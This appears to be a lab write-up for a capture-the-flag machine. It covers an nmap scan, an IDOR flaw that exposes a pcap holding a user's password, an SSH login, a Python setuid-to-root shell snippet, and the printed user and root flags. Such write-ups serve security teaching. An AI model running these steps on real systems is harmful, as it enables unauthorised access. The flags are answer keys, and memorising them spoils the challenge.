# Cap Machine
![alt text](assets/cap.png)

## Tools
- Nmap
- Wireshark
## Vulnerability
- IDOR
## Flags 
- Users Flag: d49239fc5d1a110a805251199f3d76e4
- Root FLag: 944d6193c9095447b04f2bc80194a892

# Practice
## Scanning
<pre>
$ nmap -sV -sC 10.10.10.245 
</pre>
### Result
![alt text](assets/image.png)
### Analysis
- Port: 21, 22, 80
- Service: ftp(21), ssh(22), http(80)
- port 80:
    - pages total: 4  
    - IDOR: http://10.10.10.245/data/2

# Attack
### Step 1: 
Test IDOR set prameter = 0
![alt text](assets/image-1.png)
### Step 2:
Download pcap file
### Step 3:
Pcap file Analysis, I finded Nathan's Password
![alt text](assets/image-2.png)
### Step 4:
SSH to Server
<pre>
$ ssh nathan@10.10.10.245
</pre>
![alt text](assets/image-3.png)

# Find Flag
- User Flag: /home/nathan/user.txt
- Privilege Escalation
    - use LinPEAS
    - get root: 
    <pre>
    >>> import os
    >>> os.setuid(0)
    >>> os.system("/bin/bash")
    </pre>
    ====> Root Flag: /root/root.txt